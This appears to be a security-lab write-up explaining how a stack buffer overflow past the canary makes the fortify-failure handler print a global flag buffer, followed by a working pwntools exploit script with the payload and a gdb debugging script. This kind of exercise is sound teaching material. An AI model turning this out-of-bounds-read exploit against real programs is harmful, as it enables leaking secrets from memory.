## Description
So in this case, we have a buffer that can overflow the stack by quite a lot. Upon failing the canary check when exiting from main, we can get a segmentation fault when an instruction in `__wrap___fortify_fail`, presumably the function that prints out the error message, attempts to dereference the value of eax, which ends up being controlled by the buffer overflow when `read` is called. The program already called `read_flag` which reads the flag into the global `flag` buffer. We see eax is being used to print out the error message using fprintf. So if we instead overwrite it with the address of `flag`, we can have the error message print out the flag! Out-of-bounds read.
## Exploit

```
#!/usr/bin/env python3
from pwn import * 
import sys
context.update(arch='i386', os='linux')
TARGET = '/home/lab04/ssp/target'

"""
"""
payload = b'XXXX'
payload += b'A'*(500-len(payload))
payload += b'B'*64
#payload += p32(0xffffdcdc)
payload += b'AAAA'
payload += p32(0x80e4f20) # flag (overwrite eax)


# gdb script
gdbscript = '''
init-pwndbg
b *main
c
b *__wrap___fortify_fail
b *__wrap___fortify_fail+117
'''

if '-d' in sys.argv: 
    p = gdb.debug([TARGET], env={}, gdbscript=gdbscript)
else: 
    p = process([TARGET], env={})

# send the payload here
p.sendline(payload)
p.interactive()

```
